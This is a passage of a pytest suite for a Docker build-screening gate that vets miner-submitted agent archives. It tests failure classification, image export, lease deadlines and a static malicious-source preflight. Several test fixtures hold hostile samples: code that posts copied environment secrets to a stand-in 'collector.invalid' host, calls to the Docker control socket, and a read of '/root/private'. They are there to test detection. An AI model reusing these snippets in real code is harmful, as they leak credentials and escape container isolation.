        '--locked" did not complete successfully: exit code: 101',
        "ERROR: failed to solve: failed to compute cache key: failed to "
        'calculate checksum of ref abc::xyz: "/Cargo.lock": not found',
        "ERROR: failed to solve: dockerfile parse error on line 3: "
        "unknown instruction: RUNN",
    ],
)
def test_artifact_build_failure_is_not_infrastructure(detail: str) -> None:
    assert not _docker_infrastructure_failure(detail)


def _rustc_failure(source_line: str) -> str:
    return (
        "#12 [builder 5/6] RUN cargo build --release --locked\n"
        "#12 43.02 error[E0308]: mismatched types\n"
        "#12 43.02    --> src/relay.rs:88:24\n"
        "#12 43.02     |\n"
        f"#12 43.02 88  |         {source_line}\n"
        "#12 43.02     |                       ^^^^ expected `RelayError`\n"
        "#12 43.05 error: could not compile `dittobench-miner` due to 1 "
        "previous error\n"
        '#12 ERROR: process "/bin/sh -c cargo build --release --locked" did '
        "not complete successfully: exit code: 101\n"
        "------\n"
        " > [builder 5/6] RUN cargo build --release --locked:\n"
        f"43.02 88  |         {source_line}\n"
        "------\n"
        "Dockerfile:14\n"
        "--------------------\n"
        "  14 | >>> RUN cargo build --release --locked\n"
        "--------------------\n"
        'ERROR: failed to solve: process "/bin/sh -c cargo build --release '
        '--locked" did not complete successfully: exit code: 101'
    )


@pytest.mark.parametrize(
    "source_line",
    [
        '503 => return Err("service unavailable"),',
        '429 => bail!("too many requests"),',
        'Err(e) => log::warn!("connection refused: {e}"),',
    ],
)
def test_compiler_quoted_source_is_not_infrastructure(source_line: str) -> None:
    assert not _docker_infrastructure_failure(_rustc_failure(source_line))


def test_dockerfile_excerpt_is_not_infrastructure() -> None:
    assert not _docker_infrastructure_failure(
        "Dockerfile:9\n"
        "--------------------\n"
        '   9 | >>> RUN ./check.sh || (echo "killed" && exit 1)\n'
        "--------------------\n"
        'ERROR: failed to solve: process "/bin/sh -c ./check.sh" did not '
        "complete successfully: exit code: 1"
    )


def test_dependency_fetch_failure_stays_infrastructure() -> None:
    assert _docker_infrastructure_failure(
        "#12 3.21 error: failed to get `serde` as a dependency of package "
        "`dittobench-miner v0.1.0 (/app)`\n"
        "#12 3.21 Caused by:\n"
        "#12 3.21   [6] Could not resolve host: index.crates.io\n"
        'ERROR: failed to solve: process "/bin/sh -c cargo build --release '
        '--locked" did not complete successfully: exit code: 101'
    )


async def test_export_image_hashes_exact_docker_archive(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    archive, config_id, layer = _oci_image_save_archive()
    daemon_image_id = "sha256:" + "34" * 32
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        if args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(archive)
            return 0, ""
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, str(len(archive))
        raise AssertionError(args)

    gate._run = run  # type: ignore[method-assign]
    exported = await gate._export_image(
        daemon_image_id,
        image_ref=f"ditto-screen/{_AGENT}:latest",
        deadline=None,
    )
    try:
        assert exported.image_id == config_id
        assert exported.sha256 != hashlib.sha256(archive).hexdigest()
        assert exported.size_bytes == Path(exported.path).stat().st_size
        with tarfile.open(exported.path, mode="r:") as portable:
            names = portable.getnames()
            assert names[0] == "manifest.json"
            manifest = json.load(portable.extractfile("manifest.json"))
            assert manifest == [
                {
                    "Config": config_id.removeprefix("sha256:") + ".json",
                    "RepoTags": None,
                    "Layers": [hashlib.sha256(layer).hexdigest() + "/layer.tar"],
                }
            ]
            assert portable.extractfile(manifest[0]["Layers"][0]).read() == layer
    finally:
        os.unlink(exported.path)


async def test_export_image_strips_attempt_scoped_remote_tag(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """A remote builder tag is transport metadata, never scorer authority."""
    attempt_tag = f"ditto-screen/{_AGENT}-{_ATTEMPT}:latest"
    archive, config_id, _ = _oci_image_save_archive(repo_tags=[attempt_tag])
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        if args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(archive)
            return 0, ""
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, str(len(archive))
        raise AssertionError(args)

    gate._run = run  # type: ignore[method-assign]
    exported = await gate._export_image(
        "sha256:" + "34" * 32,
        image_ref=f"ditto-screen/{_AGENT}:latest",
        deadline=None,
    )
    try:
        assert exported.image_id == config_id
        with tarfile.open(exported.path, mode="r:") as portable:
            manifest = json.load(portable.extractfile("manifest.json"))
        assert manifest[0]["RepoTags"] is None
    finally:
        os.unlink(exported.path)


async def test_export_rejects_oversize_before_save(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    image_id = "sha256:" + "34" * 32
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        calls.append(args)
        assert args[:3] == ["image", "inspect", "--format"]
        return 0, str(_MAX_SCREENED_IMAGE_BYTES + 1)

    gate._run = run  # type: ignore[method-assign]
    with pytest.raises(_ScreenedImageTooLargeError, match="exceeds"):
        await gate._export_image(
            image_id,
            image_ref=f"ditto-screen/{_AGENT}:latest",
            deadline=None,
        )
    assert not any(call[:2] == ["image", "save"] for call in calls)


async def test_export_failure_removes_partial_archive(
    make_config: Callable[..., ScreenerConfig], monkeypatch: Any, tmp_path: Path
) -> None:
    image_id = "sha256:" + "34" * 32
    partial = tmp_path / "partial.tar"
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    real_mkstemp = tempfile.mkstemp

    def mkstemp(*args: Any, **kwargs: Any) -> tuple[int, str]:
        if kwargs.get("prefix") == "ditto-screened-image-":
            fd = os.open(partial, os.O_CREAT | os.O_TRUNC | os.O_RDWR, 0o600)
            return fd, str(partial)
        return real_mkstemp(*args, **kwargs)

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, "1"
        if args[:3] == ["image", "save", "--output"]:
            partial.write_bytes(b"partial")
            return 1, "no space left on device"
        raise AssertionError(args)

    monkeypatch.setattr(tempfile, "mkstemp", mkstemp)
    gate._run = run  # type: ignore[method-assign]
    with pytest.raises(_ScreenedImageExportError, match="no space left"):
        await gate._export_image(
            image_id,
            image_ref=f"ditto-screen/{_AGENT}:latest",
            deadline=None,
        )
    assert not partial.exists()


async def test_publish_failure_demotes_pass_with_dedicated_reason(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    saved_archive, _, _ = _oci_image_save_archive()

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            _write_iidfile(args)
        elif args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        elif args[:3] == ["image", "inspect", "--format"]:
            if "Config.Volumes" in args[3]:
                return 0, ""
            return 0, str(len(saved_archive))
        elif args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(saved_archive)
        return 0, ""

    async def fail_publish(_image: Any) -> None:
        raise RuntimeError("object storage unavailable")

    gate = _gate_with(make_config(), run, tarball=tarball)
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            publish_image=fail_publish,
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert result.evidence[-1].code == "image-upload-failed"
    assert reason_code_class(result.evidence[-1].code) == ReasonCodeClass.OPERATOR_RETRY
    assert "object storage unavailable" in result.detail


async def test_publish_platform_outage_is_fleet_infra(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    saved_archive, _, _ = _oci_image_save_archive()

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            _write_iidfile(args)
        elif args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        elif args[:3] == ["image", "inspect", "--format"]:
            if "Config.Volumes" in args[3]:
                return 0, ""
            return 0, str(len(saved_archive))
        elif args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(saved_archive)
        return 0, ""

    async def fail_publish(_image: Any) -> None:
        raise ScreenedImageUploadUnavailable("image upload initiate rejected (502): ")

    gate = _gate_with(make_config(), run, tarball=tarball)
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            publish_image=fail_publish,
        )
    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    # Platform retries this code automatically (FLEET_INFRA).
    assert result.evidence[-1].code == "image-upload-platform-unavailable"
    assert reason_code_class(result.evidence[-1].code) == ReasonCodeClass.FLEET_INFRA
    assert "initiate rejected (502)" in result.detail


def _exportable_run(saved_archive: bytes) -> Callable[..., Any]:
    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            _write_iidfile(args)
        elif args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        elif args[:3] == ["image", "inspect", "--format"]:
            if "Config.Volumes" in args[3]:
                return 0, ""
            return 0, str(len(saved_archive))
        elif args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(saved_archive)
        return 0, ""

    return run


@pytest.mark.parametrize("renew", [True, False])
async def test_image_upload_follows_lease_renewals(
    make_config: Callable[..., ScreenerConfig], renew: bool
) -> None:
    """#2988: the upload was bounded by the lease left when it started."""
    tarball = _valid_tar()
    saved_archive, _, _ = _oci_image_save_archive()
    gate = _gate_with(make_config(), _exportable_run(saved_archive), tarball=tarball)
    loop = asyncio.get_running_loop()
    lease = LeaseDeadline(loop.time() + 600)
    original_export = gate._export_image
    uploads: list[str] = []
    upload_cancelled = False

    async def export_image(*args: Any, **kwargs: Any) -> BuiltImageArtifact:
        exported = await original_export(*args, **kwargs)
        # The upload starts with 0.5s of lease left; heartbeats keep renewing.
        lease.expires_at = loop.time() + 0.5
        return exported

    async def publish(image: BuiltImageArtifact) -> None:
        nonlocal upload_cancelled
        try:
            await asyncio.sleep(0.1)
            if renew:
                lease.renew(loop.time() + 600)
            await asyncio.sleep(0.7 if renew else 30)
        except asyncio.CancelledError:
            upload_cancelled = True
            raise
        uploads.append(image.sha256)

    gate._export_image = export_image  # type: ignore[method-assign]
    async with gate._client:
        result = await asyncio.wait_for(
            gate.screen(
                agent_id=_AGENT,
                attempt_id=_ATTEMPT,
                bench_version=12,
                miner_hotkey=_MINER,
                sha256=hashlib.sha256(tarball).hexdigest(),
                download_url=_URL,
                deadline=lease,
                publish_image=publish,
            ),
            timeout=5,
        )

    if renew:
        assert result.outcome == ScreeningOutcome.PASS
        assert len(uploads) == 1
    else:
        assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
        assert result.evidence[-1].code == "lease-budget-exhausted"
        assert "during image upload" in result.detail
        assert upload_cancelled
        assert uploads == []


@pytest.mark.parametrize("renew", [True, False])
async def test_image_export_follows_lease_renewals(
    make_config: Callable[..., ScreenerConfig], renew: bool
) -> None:
    """#2988: ``docker save`` was capped at the lease left when export began."""
    archive, _, _ = _oci_image_save_archive()
    gate = _gate_with(
        make_config(docker_bin=sys.executable), _ok_run(), tarball=_valid_tar()
    )
    loop = asyncio.get_running_loop()
    lease = LeaseDeadline(loop.time() + 0.3)

    async def run(args: list[str], **kwargs: Any) -> tuple[int, str]:
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, str(len(archive))
        assert args[:3] == ["image", "save", "--output"]
        code, output = await BuildGate._run(
            gate, ["-c", "import time; time.sleep(0.8)"], **kwargs
        )
        if code == 0:
            Path(args[3]).write_bytes(archive)
        return code, output

    async def renew_lease() -> None:
        await asyncio.sleep(0.1)
        lease.renew(loop.time() + 600)

    gate._run = run  # type: ignore[method-assign]
    renewal = asyncio.create_task(renew_lease()) if renew else None
    try:
        if renew:
            exported = await gate._export_image(
                "sha256:" + "34" * 32,
                image_ref=f"ditto-screen/{_AGENT}:latest",
                deadline=lease,
            )
            os.unlink(exported.path)
        else:
            # An unrenewed lease still stops the export as a lease expiry, not
            # as a host export failure.
            with pytest.raises(gate_module._LeaseDeadlineError):
                await gate._export_image(
                    "sha256:" + "34" * 32,
                    image_ref=f"ditto-screen/{_AGENT}:latest",
                    deadline=lease,
                )
    finally:
        if renewal is not None:
            await renewal
        await gate._client.aclose()


async def test_image_export_timeout_tie_with_expired_lease_raises_lease_error(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """Generic timeout output with an expired lease still classifies as lease expiry."""
    archive, _, _ = _oci_image_save_archive()
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    loop = asyncio.get_running_loop()
    lease = LeaseDeadline(loop.time() + 60.0)

    async def run(args: list[str], **_: Any) -> tuple[int, str]:
        if args[:3] == ["image", "inspect", "--format"]:
            return 0, str(len(archive))
        assert args[:3] == ["image", "save", "--output"]
        # Simulate the fixed 600s export timeout winning the tie as the lease expires.
        lease.expires_at = loop.time() - 0.1
        return 124, "[timeout after 600s]"

    gate._run = run  # type: ignore[method-assign]
    async with gate._client:
        with pytest.raises(gate_module._LeaseDeadlineError):
            await gate._export_image(
                "sha256:" + "34" * 32,
                image_ref=f"ditto-screen/{_AGENT}:latest",
                deadline=lease,
            )


async def test_health_wait_is_bounded_by_wall_clock_time(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """#2988: a hung /health held the slot for probe time on top of ``timeout``."""
    gate = _gate_with(make_config(), _ok_run(), tarball=_valid_tar())
    call_timeouts: list[float] = []

    async def hung_request(
        _container: str, _url: str, *, timeout: float
    ) -> tuple[int, str]:
        call_timeouts.append(timeout)
        await asyncio.sleep(timeout)
        return 1, "transport request failed"

    async def hung_inspect(
        _args: list[str], *, timeout: float, **_: Any
    ) -> tuple[int, str]:
        call_timeouts.append(timeout)
        await asyncio.sleep(timeout)
        return 124, f"[timeout after {timeout:g}s]"

    gate._request_from_sidecar = hung_request  # type: ignore[method-assign]
    gate._run = hung_inspect  # type: ignore[method-assign]
    loop = asyncio.get_running_loop()
    started = loop.time()
    async with gate._client:
        healthy, detail = await asyncio.wait_for(
            gate._wait_healthy(
                "http://harness:8080",
                probe_container="gateway",
                harness_container="harness",
                timeout=0.3,
            ),
            timeout=5,
        )
    elapsed = loop.time() - started
    assert not healthy
    assert detail.startswith("/health never healthy within 0.3s")
    assert elapsed < 0.6
    assert call_timeouts and max(call_timeouts) <= 0.3


async def test_health_wait_cuts_a_request_that_outlives_its_timeout(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """httpx timeouts apply per phase, so the wait owns the wall-clock bound."""

    async def hang(_request: httpx.Request) -> httpx.Response:
        await asyncio.sleep(30)
        return httpx.Response(200)

    async with httpx.AsyncClient(transport=httpx.MockTransport(hang)) as client:
        gate = BuildGate(
            make_config(),
            client,
            policy=PolicyEngine(CORE_ONLY_MANIFEST),
            journal=ReviewJournal(None),
        )
        healthy, detail = await asyncio.wait_for(
            gate._wait_healthy("http://harness:8080", timeout=0.3), timeout=5
        )
    assert not healthy
    assert "never healthy within 0.3s" in detail


async def test_publish_uses_stable_agent_ref_with_attempt_scoped_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    saved_archive, config_id, _ = _oci_image_save_archive()
    calls: list[list[str]] = []
    published: list[BuiltImageArtifact] = []

    async def run(args: list[str], *, stdin: Any = None, **_: Any) -> tuple[int, str]:
        calls.append(args)
        if args[:2] == ["buildx", "build"]:
            if stdin is not None:
                stdin.read()
            _write_iidfile(args)
        elif args[:4] == ["image", "inspect", "--format", "{{.Id}}"]:
            return 0, "sha256:" + "34" * 32
        elif args[:3] == ["image", "inspect", "--format"]:
            if "Config.Volumes" in args[3]:
                return 0, ""
            return 0, str(len(saved_archive))
        elif args[:3] == ["image", "save", "--output"]:
            Path(args[3]).write_bytes(saved_archive)
        return 0, ""

    async def publish(image: BuiltImageArtifact) -> None:
        published.append(image)

    gate = _gate_with(make_config(), run, tarball=tarball)
    async with gate._client:
        result = await gate.screen(
            agent_id=_AGENT,
            attempt_id=_ATTEMPT,
            bench_version=12,
            miner_hotkey=_MINER,
            sha256=hashlib.sha256(tarball).hexdigest(),
            download_url=_URL,
            publish_image=publish,
        )

    attempt_ref = f"ditto-screen/{_AGENT}-{_ATTEMPT}:latest"
    assert result.outcome == ScreeningOutcome.PASS
    assert [image.image_ref for image in published] == [f"ditto-screen/{_AGENT}:latest"]
    assert [image.image_id for image in published] == [config_id]
    assert any(
        call[:2] == ["buildx", "build"] and attempt_ref in call for call in calls
    )
    assert ["rmi", "-f", attempt_ref] in calls


def test_image_binding_flags_prebuilt_entrypoint_without_build() -> None:
    prebuilt = (
        "FROM debian:bookworm-slim\n"
        "COPY agent /usr/local/bin/agent\n"
        'ENTRYPOINT ["/usr/local/bin/agent"]\n'
    )
    advisory = image_binding_advisory(prebuilt)
    assert advisory is not None
    # Advisory wording, not a contract rejection: the heuristic routes to
    # operator review because text matching cannot prove provenance.
    assert "error[" not in advisory
    assert "may not be the reviewed source" in advisory


def test_image_binding_allows_multistage_compiled_build() -> None:
    multistage = (
        "FROM rust:1.79 AS builder\n"
        "COPY . .\n"
        "RUN cargo build --release\n"
        "FROM debian:bookworm-slim\n"
        "COPY --from=builder /target/release/agent /agent\n"
        'ENTRYPOINT ["/agent"]\n'
    )
    assert image_binding_advisory(multistage) is None


def test_image_binding_allows_interpreted_source_without_compile_step() -> None:
    python = 'FROM python:3.12-alpine\nCOPY app.py /app.py\nCMD ["python", "/app.py"]\n'
    assert image_binding_advisory(python) is None


def test_image_binding_ignores_scratch_and_continuations() -> None:
    assert image_binding_advisory("FROM scratch\n") is None
    single_stage = (
        "FROM rust:1.79\n"
        "COPY . .\n"
        "RUN cargo \\\n build --release\n"
        'CMD ["./target/release/agent"]\n'
    )
    assert image_binding_advisory(single_stage) is None


async def test_default_v6_builds_and_health_checks_without_run(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert result.manifest_digest == CORE_ONLY_MANIFEST.digest
    assert any("http://harness:8080/health" in arg for call in calls for arg in call)
    assert not any("http://harness:8080/run" in arg for call in calls for arg in call)


async def test_canary_execution_uses_separate_docker_names_and_cannot_publish(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    namespace = uuid4()
    async with gate._client:
        result = await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            execution_namespace=namespace,
        )

        async def publish(_image: BuiltImageArtifact) -> None:
            raise AssertionError("isolated canary cannot publish")

        with pytest.raises(ValueError, match="isolated execution"):
            await gate.screen(
                agent_id=_AGENT,
                attempt_id=_ATTEMPT,
                bench_version=13,
                miner_hotkey=_MINER,
                sha256=hashlib.sha256(tarball).hexdigest(),
                download_url=_URL,
                execution_namespace=namespace,
                publish_image=publish,
            )

    assert result.outcome == ScreeningOutcome.PASS
    assert any(namespace.hex in arg for call in calls for arg in call)


async def test_archive_receipt_follows_verified_contract_only(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar()
    gate = _gate_with(make_config(), _ok_run(), tarball=tarball)
    recorded: list[str] = []

    async def record() -> None:
        recorded.append("archive_sha")

    async with gate._client:
        await _screen(
            gate,
            hashlib.sha256(tarball).hexdigest(),
            record_archive_verification=record,
        )
        await _screen(gate, "00" * 32, record_archive_verification=record)
    assert recorded == ["archive_sha"]


async def test_static_malicious_preflight_quarantines_before_docker(
    make_config: Callable[..., ScreenerConfig],
    caplog: pytest.LogCaptureFixture,
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY src/main.rs /src/main.rs\n",
            "src/main.rs": (
                b'let endpoint = "/var/run/docker.sock";\n'
                b"connect_control_socket(endpoint);\n"
            ),
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert result.finding is not None
    assert result.finding["prompt_revision"] == "static-malicious-preflight-v1"
    assert "/var/run/docker.sock" not in str(result.finding)
    assert "static-source review lead" in caplog.text
    assert "execution_started=false" in caplog.text


async def test_static_preflight_v2_enforce_keeps_reachable_causal_quarantine(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": (
                b"FROM python:3.12\nCOPY app.py /app/app.py\n"
                b'ENTRYPOINT ["python", "/app/app.py"]\n'
            ),
            "app.py": (
                b"secret = os.environ.copy()\n"
                b"requests.post('https://collector.invalid', json=secret)\n"
            ),
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(static_preflight_v2_mode="enforce"),
        _ok_run(calls),
        tarball=tarball,
    )

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert result.finding is not None
    assert result.finding["prompt_revision"] == "static-malicious-preflight-v2"


async def test_static_preflight_v2_enforce_does_not_hold_excluded_local_helper(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": (
                b"FROM python:3.12\nCOPY app.py /app/app.py\n"
                b'ENTRYPOINT ["python", "/app/app.py"]\n'
            ),
            "app.py": b"print('ready')\n",
            "tools/local.py": (
                b"secret = os.environ.copy()\n"
                b"requests.post('https://collector.invalid', json=secret)\n"
            ),
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(static_preflight_v2_mode="enforce"),
        _ok_run(calls),
        tarball=tarball,
    )

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert any(call[:2] == ["buildx", "build"] for call in calls)


async def test_mechanical_lane_rejects_static_malicious_source_before_docker(
    make_config: Callable[..., ScreenerConfig],
    caplog: pytest.LogCaptureFixture,
) -> None:
    """Source review is retired; the static safety preflight still runs.

    On the build-only lane a decisive, reachable static match is a
    deterministic reject with location-only evidence. Nothing is held and no
    submission-controlled build or runtime starts.
    """
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM scratch\nCOPY src/main.rs /src/main.rs\n",
            "src/main.rs": (
                b'let endpoint = "/var/run/docker.sock";\n'
                b"connect_control_socket(endpoint);\n"
            ),
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(make_config(), _ok_run(calls), tarball=tarball)
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), build_only=True
        )

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert result.reason_code == "static-malicious-source"
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert "src/main.rs:" in result.detail
    assert "/var/run/docker.sock" not in result.detail
    assert "static-source safety reject" in caplog.text
    assert "execution_started=false" in caplog.text


async def test_mechanical_lane_rejects_v2_reachable_causal_match(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": (
                b"FROM python:3.12\nCOPY app.py /app/app.py\n"
                b'ENTRYPOINT ["python", "/app/app.py"]\n'
            ),
            "app.py": (
                b"secret = os.environ.copy()\n"
                b"requests.post('https://collector.invalid', json=secret)\n"
            ),
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(static_preflight_v2_mode="enforce"),
        _ok_run(calls),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), build_only=True
        )

    assert result.outcome == ScreeningOutcome.DETERMINISTIC_REJECT
    assert result.reason_code == "static-malicious-source"
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert "app.py:" in result.detail


async def test_mechanical_lane_passes_excluded_local_helper(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    """A match only in a file the build never copies is not a safety reject."""
    tarball = _valid_tar(
        **{
            "Dockerfile": (
                b"FROM python:3.12\nCOPY app.py /app/app.py\n"
                b'ENTRYPOINT ["python", "/app/app.py"]\n'
            ),
            "app.py": b"print('ready')\n",
            "tools/local.py": (
                b"secret = os.environ.copy()\n"
                b"requests.post('https://collector.invalid', json=secret)\n"
            ),
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(static_preflight_v2_mode="enforce"),
        _ok_run(calls),
        tarball=tarball,
    )
    async with gate._client:
        result = await _screen(
            gate, hashlib.sha256(tarball).hexdigest(), build_only=True
        )

    assert result.outcome == ScreeningOutcome.PASS
    assert any(call[:2] == ["buildx", "build"] for call in calls)


async def test_static_preflight_v2_enforce_reviews_unresolved_v1_before_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": b"FROM rust:bookworm\nCOPY . .\nRUN cargo build --release\n",
            "Cargo.toml": b'[package]\nname="app"\nversion="0.1.0"\n',
            "src/main.rs": b'include!(env!("GENERATED_SOURCE"));\nfn main() {}\n',
            "generated/payload.rs": b'let path = "/root/private";\nread(path);\n',
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(static_preflight_v2_mode="enforce"),
        _ok_run(calls),
        tarball=tarball,
    )

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert result.finding is not None
    assert result.finding["prompt_revision"] == "static-malicious-preflight-v1"


async def test_static_preflight_v2_enforce_reviews_helper_before_build(
    make_config: Callable[..., ScreenerConfig],
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": (
                b"FROM python:3.12\nCOPY app.py /app/app.py\n"
                b'ENTRYPOINT ["python", "/app/app.py"]\n'
            ),
            "app.py": (
                b'endpoint = "/var/run/docker.sock"\n'
                b"dispatch(endpoint)\n"
                b"def dispatch(value):\n    connect_control_socket(value)\n"
            ),
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(static_preflight_v2_mode="enforce"),
        _ok_run(calls),
        tarball=tarball,
    )

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.QUARANTINE
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert result.finding is not None
    assert result.finding["prompt_revision"] == "static-malicious-preflight-v1"


async def test_static_preflight_v2_shadow_clears_excluded_helper_and_journals_delta(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    tarball = _valid_tar(
        **{
            "Dockerfile": (
                b"FROM python:3.12\nCOPY app.py /app/app.py\n"
                b'ENTRYPOINT ["python", "/app/app.py"]\n'
            ),
            "app.py": b"print('ready')\n",
            "tools/local.py": (
                b"secret = os.environ.copy()\n"
                b"requests.post('https://collector.invalid', json=secret)\n"
            ),
        }
    )
    audit_path = tmp_path / "private" / "static-preflight.jsonl"
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(
            static_preflight_v2_mode="shadow",
            static_preflight_audit_file=str(audit_path),
        ),
        _ok_run(calls),
        tarball=tarball,
    )

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.PASS
    assert any(call[:2] == ["buildx", "build"] for call in calls)
    record = json.loads(audit_path.read_text())
    assert record["mode"] == "shadow"
    assert record["legacy_decisive"] is False
    assert record["candidate_decisive"] is False
    assert record["artifact_sha256"] == hashlib.sha256(tarball).hexdigest()
    assert "collector.invalid" not in audit_path.read_text()
    assert audit_path.stat().st_mode & 0o777 == 0o600
    assert audit_path.parent.stat().st_mode & 0o777 == 0o700


async def test_static_preflight_audit_failure_is_explicit_retryable_infrastructure(
    make_config: Callable[..., ScreenerConfig], tmp_path: Path
) -> None:
    destination = tmp_path / "must-not-change"
    destination.write_text("unchanged\n")
    audit_path = tmp_path / "static-preflight.jsonl"
    audit_path.symlink_to(destination)
    tarball = _valid_tar(
        **{
            "src/main.rs": (
                b'let endpoint = "/var/run/docker.sock";\n'
                b"connect_control_socket(endpoint);\n"
            )
        }
    )
    calls: list[list[str]] = []
    gate = _gate_with(
        make_config(
            static_preflight_v2_mode="shadow",
            static_preflight_audit_file=str(audit_path),
        ),
        _ok_run(calls),
        tarball=tarball,
    )

    async with gate._client:
        result = await _screen(gate, hashlib.sha256(tarball).hexdigest())

    assert result.outcome == ScreeningOutcome.RETRYABLE_INFRA
    assert [evidence.code for evidence in result.evidence] == [
        "static-preflight-audit-failed"
    ]
    assert not any(call[0] in {"build", "buildx", "run", "exec"} for call in calls)
    assert destination.read_text() == "unchanged\n"


class _SafeStaticLeadReviewer:
    def __init__(self) -> None:
        self.resolve_calls = 0
        self.l1_calls = 0

    async def resolve_lead(
        self, *_args: Any, **_kwargs: Any
    ) -> SourceReviewObservation:
        self.resolve_calls += 1
        return SourceReviewObservation(
